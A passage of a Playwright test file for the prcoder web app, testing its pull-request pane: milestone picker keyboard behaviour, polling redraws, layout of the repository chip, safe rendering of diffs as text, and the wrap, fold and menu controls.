  await p.clock.fastForward(61_000);
  await polled;
  await p.locator('#pr-head .pr-title', { hasText: 'Retitled on GitHub' }).waitFor();
  const move = p.locator('#pr-body .ms-move');
  assert.deepEqual([await move.isDisabled(), await move.textContent()], [true, 'Moving…'], 'after a poll');
  assert.equal(await milestoneOn(p), '4', 'and still looking where it was');
  release();
  await p.waitForSelector('#pr-body .ms-standing.on');
  assert.equal(await p.locator('#pr-body .ms-move').count(), 0);
  await p.close();
});

// A move GitHub refuses is a toast with its reason, and the button is there
// to press again, the pull request where it still is.
test('a refused move says why and leaves the pull request where it was', { skip }, async () => {
  const p = await newPage();
  await p.route('**/api/pr/milestone', (r) => r.fulfill({ status: 500, json: { error: 'gh: Validation Failed (HTTP 422)' } }));
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await pickRow(p, 'milestone', '4');
  await p.locator('#pr-body .ms-move').click();
  await p.locator('#toast.bad', { hasText: 'Validation Failed' }).waitFor();
  await p.waitForSelector('#pr-body .ms-standing.none .ms-move:not(:disabled)');
  assert.equal(await p.locator('#pr-body .ms-move').textContent(), 'Add it here');
  assert.equal(await p.locator(ML).getAttribute('class'), 'pr-milestone untriaged on');
  await p.close();
});

// A read of the milestone that fails says so in the viewer, where the list
// would be, and ⟳ asks again.
test('a failed read of a milestone says so in the viewer, and reading again clears it', { skip }, async () => {
  const p = await newPage({ st: onFour });
  let fail = true;
  await p.route('**/api/milestone', (r) => (fail ? r.fulfill({ status: 500, json: { error: 'error connecting to api.github.com' } })
    : r.fulfill({ json: viewOf(r.request().postDataJSON().number) })));
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  assert.equal(await p.locator('#pr-body .ms-error').textContent(), 'error connecting to api.github.com');
  assert.equal(await p.locator('#pr-body .ms-row').count(), 0);
  fail = false;
  await p.locator('#pr-body .ms-refresh').click();
  await p.waitForSelector('#pr-body .ms-row');
  assert.equal(await p.locator('#pr-body .ms-error').count(), 0);
  await p.close();
});

// A milestone with more open than was read says how many came.
test('a milestone with more open than was read says so under the list', { skip }, async () => {
  const p = await newPage({ st: onFour });
  await p.route('**/api/milestone', (r) => r.fulfill({ json: { ...viewOf(4), total: 640 } }));
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  assert.equal(await p.locator('#pr-body .ms-cut').textContent(), 'The 6 read of the 640 open on this milestone; the rest are on GitHub.');
  await p.close();
});

// What #188 was about, which the picker still holds to though a pick here
// only changes what is looked at: its button takes no key but the ones that
// open it, in the open list the arrows move a highlight and letters narrow
// the rows, and only Enter on the highlighted row, or a click, is a pick.
test('no key on the closed picker changes the milestone looked at, and in the open list only Enter does', { skip }, async () => {
  const p = await newPage();
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await p.focus(VP);
  for (const key of ['n', 'v', 'ArrowRight', 'ArrowLeft', 'PageDown', 'PageUp', 'Home', 'End']) {
    await p.keyboard.press(key);
    assert.equal(await isPickerOpen(p, 'milestone'), false, key);
    assert.equal(await milestoneOn(p), '', key);
  }
  await p.locator(VP).hover();
  await p.mouse.wheel(0, 300);
  await p.mouse.wheel(0, -300);
  await p.waitForTimeout(100);
  assert.equal(await milestoneOn(p), '');
  await p.focus(VP);
  await p.keyboard.press('ArrowDown');
  await p.waitForSelector(`${popOf('milestone')}:popover-open`);
  assert.ok(await p.evaluate(() => document.activeElement.matches('.picker-search')), 'the caret is in the search field');
  const at = () => p.locator(`${popOf('milestone')} [role=option][aria-selected=true]`).getAttribute('data-key');
  assert.equal(await at(), '', 'on the row being looked at: none');
  await p.keyboard.press('ArrowDown');
  await p.keyboard.press('ArrowDown');
  assert.equal(await at(), '4');
  assert.equal(await p.locator(`${popOf('milestone')} .picker-search`).getAttribute('aria-activedescendant'),
    await p.locator(`${popOf('milestone')} [data-key="4"]`).getAttribute('id'), 'and a screen reader is told which');
  await p.keyboard.press('End');
  assert.equal(await at(), '3');
  await p.keyboard.press('ArrowDown');
  assert.equal(await at(), '3', 'the list stops at its end');
  await p.keyboard.press('Home');
  assert.equal(await at(), '');
  await p.keyboard.type('not');
  assert.deepEqual(await pickerRows(p, 'milestone'), ['Not urgent']);
  assert.equal(await at(), '3', 'the first match');
  await p.waitForTimeout(100);
  assert.equal(await milestoneOn(p), '', 'nothing has been picked yet');
  await p.keyboard.press('Escape');
  assert.equal(await isPickerOpen(p, 'milestone'), false);
  assert.equal(await milestoneOn(p), '', 'nor on Escape');
  assert.ok(await p.evaluate(() => document.activeElement.matches('#pr-body .ms-pick button.picker')), 'the focus is back on the button');
  // Opened again it has forgotten what was typed.
  await p.keyboard.press('ArrowDown');
  assert.equal((await pickerRows(p, 'milestone')).length, 4);
  await p.keyboard.type('zzz');
  assert.equal(await p.locator(`${popOf('milestone')} .picker-none`).textContent(), 'no open milestone matches');
  await p.keyboard.press('Enter');
  assert.equal(await isPickerOpen(p, 'milestone'), true, 'Enter on no row is nothing');
  await p.locator(`${popOf('milestone')} .picker-search`).fill('soon');
  await p.keyboard.press('Enter');
  await p.waitForSelector(`${VP}[data-on="4"]`);
  assert.equal(p.milestonePicks, undefined, 'and a pick is a look: nothing went to GitHub');
  await p.close();
});

// The list is not in the pane, so the pane is redrawn whole by a poll and the
// list stays as it was: open, with what was typed and the caret in its field.
test('a poll that lands while the milestone list is open redraws the pane and leaves the list open', { skip }, async () => {
  const p = await newPage({ clock: true });
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await p.route('**/api/status', (r) => r.fulfill({ json: { ...status, pr: { ...pr, title: 'Retitled on GitHub', state: 'MERGED', updatedAt: '2026-09-20T00:00:00Z', milestone: null } } }));
  await openPicker(p, 'milestone');
  await p.keyboard.type('n');
  await p.keyboard.press('ArrowDown');
  const polled = p.waitForResponse('**/api/status');
  await p.clock.fastForward(61_000);
  await polled;
  await p.locator('#pr-head .pr-title', { hasText: 'Retitled on GitHub' }).waitFor();
  assert.equal(await p.locator('#pr-head .badge').textContent(), 'merged');
  assert.equal(await isPickerOpen(p, 'milestone'), true);
  assert.equal(await p.locator(`${popOf('milestone')} .picker-search`).inputValue(), 'n');
  assert.ok(await p.evaluate(() => document.activeElement.matches('.picker-search')), 'with the focus still');
  assert.equal(await p.locator(`${popOf('milestone')} [aria-selected=true]`).getAttribute('data-key'), '4', 'and the highlight where it was');
  // Anchored to the button the redraw drew, not left where the old one was.
  const [pop, button] = [await p.locator(popOf('milestone')).boundingBox(), await p.locator(VP).boundingBox()];
  assert.ok(Math.abs(pop.y - (button.y + button.height)) < 6, `under its button: ${pop.y} against ${button.y + button.height}`);
  assert.equal(await p.locator(ML).count(), 1, 'one line');
  await p.close();
});

// The read that opening the list starts is for the list being read, so its
// answer has to reach it where it is.
test('milestones read as the list opens are added to it in place', { skip }, async () => {
  const p = await newPage({ clock: true, st: onFour });
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  // Off the line first, as above: a late reach of it once the clock has moved
  // on is the read this test waits for, sent before the list opens, and the
  // list's own open then falls inside its ten seconds and reads nothing.
  await p.mouse.move(0, 0);
  await p.route('**/api/milestones', (r) => r.fulfill({ json: { ...MILESTONES, milestones: [
    { number: 4, title: 'Needed soon', dueOn: null }, { number: 1, title: 'v1.0', dueOn: '2026-11-01T00:00:00Z' },
    { number: 6, title: 'Made since', dueOn: null }] } }));
  await p.clock.fastForward(11_000);
  const read = p.waitForResponse('**/api/milestones');
  await p.focus(VP);
  await p.keyboard.press('ArrowDown');
  await read;
  await p.locator(`${popOf('milestone')} [role=option]`, { hasText: 'Made since' }).waitFor();
  assert.deepEqual(await pickerRows(p, 'milestone'), ['No milestone', 'v1.0', 'Made since', 'Needed soon'], 'in rank, and "Not urgent" has gone');
  assert.equal(await p.locator(`${popOf('milestone')} [aria-selected=true]`).getAttribute('data-key'), '4', 'the highlight stays on its row');
  assert.ok(await p.evaluate(() => document.activeElement.matches('.picker-search')), 'with the focus still');
  await p.close();
});

// The same in the other direction: a viewer nobody has pointed elsewhere
// follows the pull request to the milestone it was put on, on GitHub.
test('an open milestone list follows a milestone changed on GitHub', { skip }, async () => {
  const p = await newPage({ clock: true });
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await p.route('**/api/status', (r) => r.fulfill({ json: { ...status, pr: { ...pr, milestone: { number: 3, title: 'Not urgent', dueOn: null } } } }));
  await openPicker(p, 'milestone');
  const polled = p.waitForResponse('**/api/status');
  await p.clock.fastForward(61_000);
  await polled;
  await p.waitForSelector(`${ML}:not(.untriaged)`);
  assert.equal(await milestoneOn(p), '3');
  assert.equal(await p.locator(`${popOf('milestone')} [aria-current=true]`).getAttribute('data-key'), '3');
  await p.close();
});

// A list open for one pull request is about the wrong one once the pane has
// moved, so the move shuts it, with the viewer it belongs to.
test('a poll that moves the pane to another pull request shuts the open milestone list', { skip }, async () => {
  const p = await newPage({ clock: true });
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  const other = { ...pr, url: `${REPO}/pull/999`, number: 999, title: 'Another pull request' };
  await p.route('**/api/status', (r) => r.fulfill({ json: { ...status, pr: other } }));
  await openPicker(p, 'milestone');
  const polled = p.waitForResponse('**/api/status');
  await p.clock.fastForward(61_000);
  await polled;
  await p.locator('#pr-head .pr-title', { hasText: 'Another pull request' }).waitFor();
  assert.equal(await isPickerOpen(p, 'milestone'), false);
  // And a move made from the viewer, opened again, is about the one now on screen.
  await openViewer(p);
  await pickRow(p, 'milestone', '4');
  await p.locator('#pr-body .ms-move').click();
  await p.waitForSelector('#pr-body .ms-standing.on');
  assert.deepEqual(p.milestonePicks, [{ url: other.url, number: 4 }]);
  await p.close();
});

// And so does one that leaves the pane with no pull request at all, where
// there is no milestone line, and no viewer, for the list to hang from.
test('a poll that leaves the branch with no pull request shuts the open milestone list', { skip }, async () => {
  const p = await newPage({ clock: true });
  await p.waitForSelector(`${ML}[data-listed]`);
  await openViewer(p);
  await p.route('**/api/status', (r) => r.fulfill({ json: { ...status, pr: null } }));
  await openPicker(p, 'milestone');
  const polled = p.waitForResponse('**/api/status');
  await p.clock.fastForward(61_000);
  await polled;
  await p.waitForSelector(ML, { state: 'detached' });
  assert.equal(await isPickerOpen(p, 'milestone'), false);
  assert.equal(await p.locator('#pr-body .ms-pick').count(), 0);
  await p.close();
});

// A line of its own said where the repository was, not that it was anything
// but a fifth link -- same size, same accent, same underline as the four above
// it. The chip is what tells them apart, so what is asserted is the contrast
// and not the pill: a border where the row has none, and no underline where
// the row keeps one. Read off computed style because that is the whole change;
// there is no markup here to assert against.
test('the repository is drawn as a chip, not as a fifth link', { skip }, async () => {
  const styles = async (sel) => ({
    border: parseFloat(await styleOf(page, sel, 'border-top-width')),
    line: await styleOf(page, sel, 'text-decoration-line'),
  });
  const repo = await styles('#pr-head .pr-repo');
  const way = await styles('#pr-head .pr-links a:not(.primary, .pr-repo)');
  assert.ok(repo.border > 0, `the chip should have a border, ${JSON.stringify(repo)}`);
  assert.equal(repo.line, 'none', `the chip should not be underlined, ${JSON.stringify(repo)}`);
  assert.equal(way.border, 0, `the row's links should stay plain, ${JSON.stringify(way)}`);
  assert.equal(way.line, 'underline', `the row's links should stay underlined, ${JSON.stringify(way)}`);
});

// The pull request is the link in the head that gets clicked, so it is the one
// drawn as a filled button, and its row comes straight after the title -- ahead
// of the state and the branches. Order is asserted by position in the DOM,
// which is HEAD_ORDER in pr.js; change the two together.
test('the pull request is a filled button on the row under the title', { skip }, async () => {
  const pr = '#pr-head .pr-links a.primary';
  assert.equal(await page.locator(pr).textContent(), 'PR #12');
  const s = { bg: await styleOf(page, pr, 'background-color'), line: await styleOf(page, pr, 'text-decoration-line') };
  assert.notEqual(s.bg, 'rgba(0, 0, 0, 0)', `the button should be filled, ${JSON.stringify(s)}`);
  assert.equal(s.line, 'none');
  const order = await page.$$eval('#pr-head > *', (els) => els.map((e) => e.className));
  const at = (cls) => order.findIndex((c) => c.split(' ').includes(cls));
  assert.ok(at('pr-title') < at('pr-links') && at('pr-links') < at('pr-state'), order.join(' | '));
  // No dot hangs off the button or the repository chip: the first separator
  // follows `issues`, and the last precedes `milestones`.
  assert.equal(await page.locator('#pr-head .pr-links .sep').count(), 2);
});

// The point of the two spans, and the one thing here no unit test can see:
// which half of the slug survives a pane too narrow for it. The owner clips and
// the name does not, so what is left says which checkout this is -- the owner
// is the same all day.
//
// Narrowed by writing `--w-pr` on <main>, which is exactly what dragging the
// gutter writes (see panes.js): 200px is a pane someone has pulled in to give
// the terminal the window, and the stylesheet's clamp floor is 180px, so this
// is a width the app really reaches. The default 375px is checked first, both
// as the control and because a line that clips when it did not need to would
// pass every assertion below.
test('a slug wider than the pane clips the owner and keeps the name whole', { skip }, async () => {
  const fresh = await newPage();
  const box = (sel) => fresh.$eval(sel, (el) =>
    ({ scroll: el.scrollWidth, client: el.clientWidth, right: el.getBoundingClientRect().right }));
  const whole = await box('#pr-head .pr-repo');
  assert.equal(whole.scroll, whole.client, `the pane opens wide enough for the slug, ${JSON.stringify(whole)}`);

  await fresh.evaluate(() => document.querySelector('main').style.setProperty('--w-pr', '200px'));
  const owner = await box('#pr-head .pr-repo .owner');
  const name = await box('#pr-head .pr-repo .name');
  assert.ok(owner.scroll > owner.client, `the owner should be clipped, ${JSON.stringify(owner)}`);
  assert.equal(name.scroll, name.client, `the name should be whole, ${JSON.stringify(name)}`);
  // And the clipped line stays inside the pane rather than merely wearing an
  // ellipsis: a flex item that refuses to shrink overflows with one on.
  //
  // Measured on the chip rather than on the name inside it. The slug is drawn
  // in a bordered pill, so the edge that can cross the pane's is the border --
  // a name that ends 1px inside the padding with the border already outside
  // would pass this read off the span and be wrong on screen.
  const edge = () => fresh.$eval('#pr-head', (el) =>
    el.getBoundingClientRect().right - parseFloat(getComputedStyle(el).paddingRight));
  const chip = await box('#pr-head .pr-repo');
  assert.ok(chip.right <= Math.ceil(await edge()), `chip ends at ${chip.right}, head content edge ${await edge()}`);

  // At the stylesheet's 180px floor the ordering still holds: the owner has
  // given up everything before the name gives up anything.
  //
  // What this does *not* assert is that the name survives whole, which is how
  // it was written first and how it went red on CI. The name is 156px in this
  // machine's 12px system font and 162px in the runner's, against 160px of
  // content at the floor -- so the same page clips on Linux and does not on
  // macOS, and the assertion was really about a font. Anything here that
  // compares a text width against a pane width has that problem; compare the
  // two spans with each other instead, which is the claim anyway.
  await fresh.evaluate(() => document.querySelector('main').style.setProperty('--w-pr', '180px'));
  const [lastOwner, lastName] = [await box('#pr-head .pr-repo .owner'), await box('#pr-head .pr-repo .name')];
  assert.ok(lastOwner.client < lastName.client,
    `the owner should yield first, ${JSON.stringify({ lastOwner, lastName })}`);
  const lastChip = await box('#pr-head .pr-repo');
  assert.ok(lastChip.right <= Math.ceil(await edge()), `chip ends at ${lastChip.right}, head content edge ${await edge()}`);
  await fresh.close();
});

// The tokenizer runs in the page over whatever a pull request adds, so the file
// is markup-shaped on purpose: it has to come out as the same characters in
// coloured spans, never as elements. A switch to innerHTML, Prism's HTML
// output or a theme's markup would fail here.
test('a NEW file is highlighted as text, and its markup never becomes elements', { skip }, async () => {
  await page.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await page.locator('.file[data-path="evil.js"] .path').click();
  await page.waitForSelector('#diff-body .tok-string');
  assert.equal(await page.$eval('#diff h1', (el) => el.textContent), 'New');
  assert.deepEqual(await page.$$eval('#diff-body .dl', (els) => els.map((el) => el.textContent)), SOURCE.split('\n'));
  assert.equal(await page.locator('#diff-body script, #diff-body img').count(), 0);
  assert.ok(await page.locator('#diff-body .tok-comment').count(), 'the comment is a token');
  // The blank line is a row with nothing in it, which used to lay out at 0px.
  const heights = await page.$$eval('#diff-body .dl', (els) => els.map((el) => el.getBoundingClientRect().height));
  assert.equal(heights.length, 3);
  assert.ok(heights[1] > 0 && heights[1] === heights[0], `row heights ${heights}`);
});

// Retrying a failed load is a claim about the browser's module map, not about
// prcoder's cache: a module whose fetch failed is cached under its specifier
// too, so importing the same URL again rejects without a request ever going
// out. Clearing `loaded` alone left every NEW file of the session plain until a
// reload, which is what the query string in `grammar` is for -- and the second
// URL here is the only thing that proves it is doing anything. Its own page,
// because the one above has already loaded Prism successfully.
test('a NEW file is highlighted after a failed Prism load', { skip }, async () => {
  const fresh = await newPage();
  let fail = true;
  const asked = [];
  await fresh.route('**/vendor/prism.js*', (r) => {
    asked.push(new URL(r.request().url()).search);
    return fail ? r.abort() : r.continue();
  });
  const open = async () => {
    await fresh.locator('.file[data-path="evil.js"] .path').click();
    await fresh.waitForSelector('#diff-body .dl');
  };
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await open();
  assert.equal(await fresh.locator('#diff-body .tok-string').count(), 0, 'plain while the load fails');

  fail = false;
  await open();
  await fresh.waitForSelector('#diff-body .tok-string');
  assert.deepEqual(await fresh.$$eval('#diff-body .dl', (els) => els.map((el) => el.textContent)), SOURCE.split('\n'));
  assert.deepEqual(asked, ['', '?retry=1'], `prism.js was asked for as ${JSON.stringify(asked)}`);
  await fresh.close();
});

// A grammar that extends others is the one case the loader cannot treat as one
// file: prism-tsx registers nothing unless jsx and typescript are already in
// Prism.languages, and a .tsx file would open with its markup coloured as
// operators -- which is what `tsx: 'typescript'` used to do. Both halves are
// asserted, because the file highlights either way and only the token names
// say which grammar ran.
test('a .tsx file loads the grammars tsx extends, in order, before tsx', { skip }, async () => {
  const fresh = await newPage();
  const asked = [];
  fresh.on('request', (r) => {
    const m = new URL(r.url()).pathname.match(/^\/vendor\/prism\/(.+)\.js$/);
    if (m) asked.push(m[1]);
  });
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="app.tsx"] .path').click();
  await fresh.waitForSelector('#diff-body .tok-tag');
  assert.deepEqual(asked, ['jsx', 'typescript', 'tsx'], `asked for ${JSON.stringify(asked)}`);
  assert.equal(await fresh.$eval('#diff-body .tok-tag', (el) => el.textContent), 'div');
  assert.equal(await fresh.locator('#diff-body .tok-attr-name').count(), 1, 'className is an attribute');
  assert.deepEqual(await fresh.$$eval('#diff-body .dl', (els) => els.map((el) => el.textContent)), [TSX]);
  await fresh.close();
});

// Folding the terminal is for reading a diff, so the diff is what has to take
// the room -- a fold that only hid the terminal's body would leave a blank pane
// where it was. Its own page, because a fold is stored and survives a reload.
test('the terminal folds to its header, the diff takes the room, and it stays folded', { skip }, async () => {
  const fresh = await newPage();
  const height = (sel) => fresh.$eval(sel, (el) => el.getBoundingClientRect().height);
  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await fresh.locator('.file[data-path="evil.js"] .path').click();
  await fresh.waitForSelector('#diff-body .dl');
  const open = await height('#diff');

  await fresh.click('#term-fold');
  assert.equal(await fresh.locator('#term-host').isVisible(), false);
  assert.equal(await height('#term'), await height('#term > header'));
  assert.ok(await height('#diff') > open, `diff was ${open}px, is ${await height('#diff')}px`);
  assert.equal(await fresh.getAttribute('#term-fold', 'aria-expanded'), 'false');
  // The diff is 1fr now, so a drag of the line under it would set a height
  // nothing reads. A separate hide rule once lost to the show rule on order.
  assert.equal(await fresh.locator('#gut-diff').isVisible(), false, 'nothing to drag under a folded terminal');

  await fresh.reload();
  await fresh.waitForSelector('#pr-head .pr-title');
  assert.equal(await fresh.locator('#term-host').isVisible(), false, 'folded after a reload');

  await fresh.click('#term > header h1');
  assert.equal(await fresh.locator('#term-host').isVisible(), true);
  assert.equal(await fresh.getAttribute('#term-fold', 'aria-expanded'), 'true');
  await fresh.close();
});

// Wrap is a class on the pane and a rule on the rows, so what has to hold is
// the layout: a long line is one row high and scrolls the body sideways until
// Wrap is pressed, then it is taller than a short one and nothing scrolls. Its
// own page, because the choice is stored and survives a reload.
test('Wrap folds a long line inside the pane, and stays pressed across a reload', { skip }, async () => {
  const fresh = await newPage({ st: withLong(status) });
  const openLong = async () => {
    await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
    await fresh.locator('.file[data-path="long.txt"] .path').click();
    await fresh.waitForSelector('#diff-body .dl');
  };
  const rows = () => fresh.$$eval('#diff-body .dl', (els) => els.map((el) => el.getBoundingClientRect().height));
  const sideways = () => fresh.$eval('#diff-body', (el) => el.scrollWidth > el.clientWidth);
  const pressed = () => fresh.getAttribute('#diff-wrap', 'aria-pressed');
  const height = () => fresh.$eval('#diff > header', (el) => el.getBoundingClientRect().height);

  await openLong();
  assert.equal(await pressed(), 'false', 'off until pressed, for every file');
  let [long, short] = await rows();
  assert.equal(long, short, 'unwrapped, the long line is one row');
  assert.ok(await sideways(), 'and the body scrolls sideways');
  const shown = await height();
  await fresh.$eval('#diff-wrap', (el) => { el.style.display = 'none'; });
  assert.equal(shown, await height(), 'the Wrap button should not make the header taller');
  await fresh.$eval('#diff-wrap', (el) => { el.style.display = ''; });

  await fresh.click('#diff-wrap');
  assert.equal(await pressed(), 'true');
  assert.equal(await fresh.getAttribute('#diff-wrap', 'title'), 'wrap long lines (Alt+W)',
    'the state is aria-pressed alone, not a title flipped to "unwrap" as well');
  [long, short] = await rows();
  assert.ok(long > short, `wrapped, the long row (${long}px) should be taller than the short one (${short}px)`);
  assert.equal(await sideways(), false, 'and nothing scrolls sideways');

  await fresh.reload();
  await fresh.waitForSelector('#pr-head .pr-title');
  await openLong();
  assert.equal(await pressed(), 'true', 'still pressed after a reload');
  [long, short] = await rows();
  assert.ok(long > short, 'and still wrapped');

  await fresh.click('#diff-wrap');
  assert.equal(await pressed(), 'false');
  [long, short] = await rows();
  assert.equal(long, short, 'pressed again, the long line is one row');

  // Alt+W is the button from the keyboard -- unless a key is being typed, in
  // which case it is a character: the queue's input stands in for the terminal
  // and the editable items, which keys.js guards by the same rule. The body is
  // clicked only to take focus off the input; the bar would fold the pane.
  await fresh.locator('#diff-body').click();
  await fresh.keyboard.press('Alt+KeyW');
  assert.equal(await pressed(), 'true', 'Alt+W presses Wrap');
  await fresh.locator('#queue-input').focus();
  await fresh.keyboard.press('Alt+KeyW');
  assert.equal(await pressed(), 'true', 'but not while typing');
  await fresh.locator('#diff-body').click();
  await fresh.keyboard.press('Alt+KeyW');
  assert.equal(await pressed(), 'false', 'and presses it again');
  // A clicked checkbox keeps focus, and nothing is typed into one: ticking
  // *viewed* and reading on is the usual order, so Alt+W has to work from it.
  await fresh.locator('#diff-viewed').focus();
  assert.equal(await fresh.evaluate(() => document.activeElement.id), 'diff-viewed');
  await fresh.keyboard.press('Alt+KeyW');
  assert.equal(await pressed(), 'true', 'and works from a checkbox');
  await fresh.close();
});

// Safari's private mode throws on every write, and setPref says a refused
// write holds for the session -- so Wrap has to toggle both ways, and Wrap and
// the outline stay as set from one file to the next, shown or hidden, without
// storage ever taking the choice.
test('Wrap and the outline hold across files when storage refuses writes', { skip }, async () => {
  const fresh = await newPage({ st: withLong(status) });
  await fresh.addInitScript(() => {
    Storage.prototype.setItem = () => { throw new DOMException('refused', 'QuotaExceededError'); };
  });
  // Two hunks, so evil.js has an outline to hide.
  await fresh.route('**/api/diff', (r) => {
    const { path } = r.request().postDataJSON();
    if (path !== 'evil.js') return r.fallback();
    return r.fulfill({ json: { path, patch: '@@ -1,1 +1,1 @@ first\n-a\n+b\n@@ -9,1 +9,1 @@ second\n-c\n+d' } });
  });
  await fresh.reload();
  await fresh.waitForSelector('#pr-head .pr-title');
  const open = async (path) => {
    await fresh.locator('.file[data-path="' + path + '"] .path').click();
    await fresh.waitForSelector('#diff-body .dl');
  };
  const pressed = () => fresh.getAttribute('#diff-wrap', 'aria-pressed');

  await fresh.locator('#pr-head .tab', { hasText: 'Files' }).click();
  await open('long.txt');
  await fresh.click('#diff-wrap');
  assert.equal(await pressed(), 'true', 'pressed');
  await open('evil.js');
  assert.equal(await pressed(), 'true', 'still pressed on the next file');
  await fresh.click('#diff-wrap');
  assert.equal(await pressed(), 'false', 'and unpressed by a second click');
  await fresh.keyboard.press('Alt+KeyW');
  assert.equal(await pressed(), 'true', 'and Alt+W flips it too');

  // The outline is stored the same way: shown, it must stay shown, and hidden
  // again it must stay hidden.
  const hidden = () => fresh.$eval('#diff', (el) => el.classList.contains('outline-off'));
  assert.equal(await hidden(), true, 'closed until asked for');
  await fresh.click('#diff-outline-show');
  await fresh.waitForSelector('#diff-outline button');
  await open('long.txt');
  await open('evil.js');
  assert.equal(await hidden(), false, 'shown, it stays shown on the next file');
  await fresh.click('#diff-outline-hide');
  assert.equal(await hidden(), true, 'the outline hides');
  await open('long.txt');
  await open('evil.js');
  assert.equal(await hidden(), true, 'and stays hidden on the next file');
  await fresh.close();
});

// The ⟳ is drawn larger than the header's text, because at the same size this
// font makes it a speck -- and a glyph at a bigger size is how a header grows.
// So the header has to be the height it is with the ⟳ at the header's own
// size. Not the height without the button: in Firefox the button at any size
// is what sets the header's height, where in Chromium the dropdown does
// (37px and 36px on 2026-10-11, measured in each engine). The corner menu's
// test below measures the same way.
test('the ⟳ is drawn large without making the pull request header taller', { skip }, async () => {
  const height = () => page.$eval('#pr > header', (el) => el.getBoundingClientRect().height);
  const px = (sel, prop) => page.$eval(sel, (el, p) => parseFloat(getComputedStyle(el)[p]), prop);
  assert.ok(await px('#pr-refresh', 'fontSize') > await px('#pr > header', 'fontSize'), 'the ⟳ should be larger than the header text');
  const large = await height();
  await page.$eval('#pr-refresh', (el) => { el.style.fontSize = 'inherit'; el.style.lineHeight = 'inherit'; });
  const plain = await height();
  await page.$eval('#pr-refresh', (el) => { el.style.fontSize = ''; el.style.lineHeight = ''; });
  assert.equal(large, plain, 'the ⟳ should not make the header taller than it is at the header\'s size');
});

// The corner of the page is prcoder's, not the pull request pane's: the tab's
// tile and the name, as a menu. It sits in the header at the header's own
// height -- a taller summary would move every pane's top edge -- and closes
// the ways a menu does, which a <details> does not do on its own: a click
// elsewhere, Escape, a pick.
test('the corner is prcoder\'s menu, at the header\'s height, and closes like one', { skip }, async () => {
  const height = () => page.$eval('#pr > header', (el) => el.getBoundingClientRect().height);
  const whole = await height();
  await page.$eval('#menu', (el) => { el.style.display = 'none'; });
  const without = await height();
  await page.$eval('#menu', (el) => { el.style.display = ''; });
  assert.equal(whole, without, 'the menu should not make the header taller');
  assert.equal(await page.textContent('#pr > header h1'), 'prcoder');
  assert.equal(await page.getAttribute('#logo', 'src'),
    await page.getAttribute('link[rel=icon]', 'href'), 'the tile is the tab\'s icon');
  const open = () => page.$eval('#menu', (el) => el.open);
  assert.equal(await open(), false);
  await page.click('#menu > summary');
  assert.equal(await open(), true);
  // The hint is spelled for the keyboard the page is on, as the sheet's are:
  // the same text as the sheet's last row, Alt+/ itself.
  const slash = await page.$eval('#keys-list tr:last-child kbd', (el) => el.textContent);
  assert.match(slash, /\/$/);
  assert.deepEqual(await page.$$eval('#menu-list > :is(a, button, span)', (els) => els.map((el) => el.textContent.trim())),
    [`Keyboard shortcuts ${slash}`, 'Documentation', 'Report an issue', 'Repository', 'Quit prcoder…', 'prcoder 0.0.0-test']);
  for (const id of ['menu-docs', 'menu-issue', 'menu-repo']) {
    assert.match(await page.getAttribute(`#${id}`, 'href'), /^https:\/\/github\.com\/gaurav\/prcoder/);
    assert.equal(await page.getAttribute(`#${id}`, 'target'), '_blank');
  }
  await page.click('#pr-body');
  assert.equal(await open(), false, 'a click elsewhere closes it');
  await page.click('#menu > summary');
  await page.keyboard.press('Escape');
  assert.equal(await open(), false, 'so does Escape');
  // From an item, too, and the focus goes back to the menu rather than
  // staying on an item the close has just hidden.
  await page.click('#menu > summary');
  await page.focus('#menu-docs');
  await page.keyboard.press('Escape');
  assert.equal(await open(), false, 'Escape from an item closes it');
  assert.equal(await page.evaluate(() => document.activeElement === document.querySelector('#menu > summary')), true,
    'and the focus is on the menu');
  await page.click('#menu > summary');
  await page.click('#menu-keys');
  assert.equal(await open(), false, 'and a pick');
  assert.equal(await page.$eval('#keys', (d) => d.open), true, 'which opened the sheet');
  // The pick it was opened from is hidden in the closed menu, so the focus
  // goes back to the menu itself rather than falling out of the page.
  // Waited for: the close event is a task of its own, which Chromium runs
  // after a click has returned.
  const onMenu = () => page.waitForFunction(() => document.activeElement === document.querySelector('#menu > summary'),
    null, { timeout: 2000 }).then(() => true, () => false);
  await page.keyboard.press('Escape');
  assert.equal(await page.$eval('#keys', (d) => d.open), false);
  assert.equal(await onMenu(), true, 'Escape hands the focus to the menu');
  await page.click('#menu > summary');
  await page.click('#menu-keys');
  await page.click('#keys-close');
  assert.equal(await page.$eval('#keys', (d) => d.open), false);
  assert.equal(await onMenu(), true, 'so does the ✕');
  // Alt+/ from an item opens the sheet over the open menu. Escape closes the
  // sheet and only the sheet: the item it hands the focus back to is still
  // showing, rather than hidden in a menu closed behind the sheet.
  await page.click('#menu > summary');
  await page.focus('#menu-docs');
  await page.keyboard.press('Alt+Slash');
  assert.equal(await page.$eval('#keys', (d) => d.open), true, 'Alt+/ from an item');
  await page.keyboard.press('Escape');
  assert.equal(await page.$eval('#keys', (d) => d.open), false);
  assert.equal(await open(), true, 'the menu behind the sheet stays open');
  assert.equal(await page.evaluate(() => document.activeElement?.id), 'menu-docs', 'with the focus on its item');
  await page.keyboard.press('Escape');
  assert.equal(await open(), false);
  // Nor does a click in the sheet close the menu behind it: on its padding,
  // or on the ✕, which closes the sheet and hands the focus to the item.
  await page.click('#menu > summary');
  await page.focus('#menu-docs');
  await page.keyboard.press('Alt+Slash');
  const edge = await page.$eval('#keys', (d) => { const r = d.getBoundingClientRect(); return { x: r.left + 4, y: r.top + r.height / 2 }; });
  await page.mouse.click(edge.x, edge.y);
  assert.equal(await open(), true, 'a click on the sheet leaves the menu open');
  await page.click('#keys-close');
  assert.equal(await open(), true, 'and so does its ✕');
  assert.equal(await page.evaluate(() => document.activeElement?.id), 'menu-docs', 'with the focus on its item');
